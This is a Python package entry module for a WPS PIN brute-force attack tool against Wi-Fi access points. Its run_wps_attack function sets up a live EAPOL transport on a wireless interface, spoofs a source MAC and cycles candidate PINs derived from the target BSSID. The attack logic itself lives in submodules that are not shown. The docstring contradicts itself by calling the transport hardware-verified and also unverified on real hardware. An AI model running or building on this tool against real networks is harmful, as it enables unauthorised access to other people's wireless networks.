"""In-house WPS external-registrar PIN attack.

Public surface (import-compatible with the CLI command):

- ``generate_pin(bssid) -> list[str]`` — default/derived candidate PINs.
- ``validate_pin(pin) -> bool`` — 8-digit checksum validation.
- ``run_wps_attack(...) -> WPSAttackResult`` — build transport + attack and run.
- ``WPSAttackResult`` — outcome dataclass.

Internals live in submodules: :mod:`crypto` (DH/KDF/keys), :mod:`_aes`
(vendored AES), :mod:`messages` (WSC codec), :mod:`keyspace` (PIN space),
:mod:`attack` (registrar state machine), :mod:`transport` (live EAPOL —
experimental, hardware-verified).
"""

from __future__ import annotations

from collections.abc import Callable

from .attack import RegistrarAttack, WPSAttackResult
from .keyspace import default_pins, validate_pin
from .transport import LiveTransport

__all__ = [
    "WPSAttackResult",
    "generate_pin",
    "run_wps_attack",
    "validate_pin",
]


def generate_pin(bssid: str) -> list[str]:
    """Default/derived candidate WPS PINs for *bssid* (checksum-valid)."""
    return default_pins(bssid)


def run_wps_attack(
    bssid: str,
    src_mac: bytes | str,
    iface: str,
    pins: list[str] | None = None,
    duration: float = 60.0,
    on_progress: Callable[[str], None] | None = None,
) -> WPSAttackResult:
    """Build a live transport + registrar attack and run it.

    The live transport is experimental and hardware-verified only; a run on
    real hardware is unverified until confirmed on a NetHunter device.
    """
    if isinstance(src_mac, str):
        src_mac = bytes.fromhex(src_mac.replace(":", ""))
    bssid_bytes = bytes.fromhex(bssid.replace(":", "").lower())
    transport = LiveTransport(iface=iface, bssid=bssid_bytes, src_mac=src_mac)
    attack = RegistrarAttack(bssid=bssid, src_mac=src_mac, transport=transport)
    return attack.run(pins=pins, duration=duration, on_progress=on_progress)
